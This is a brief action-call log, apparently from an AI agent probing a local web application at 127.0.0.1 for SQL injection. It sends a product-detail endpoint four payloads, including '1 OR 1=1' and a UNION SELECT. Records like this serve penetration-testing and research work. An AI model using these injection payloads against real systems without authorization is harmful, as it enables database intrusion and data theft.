# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"concurrent":4,"fuzztag":true,"max-requests":4,"url":"http://127.0.0.1:8081/sku_product_detail.php?id={{params(p)}}","variables":{"p":["1","1'","1 OR 1=1","1 union select 1,2,3,4,5,6-- -"]}},"identifier":"detail_sqli_probe"}
```

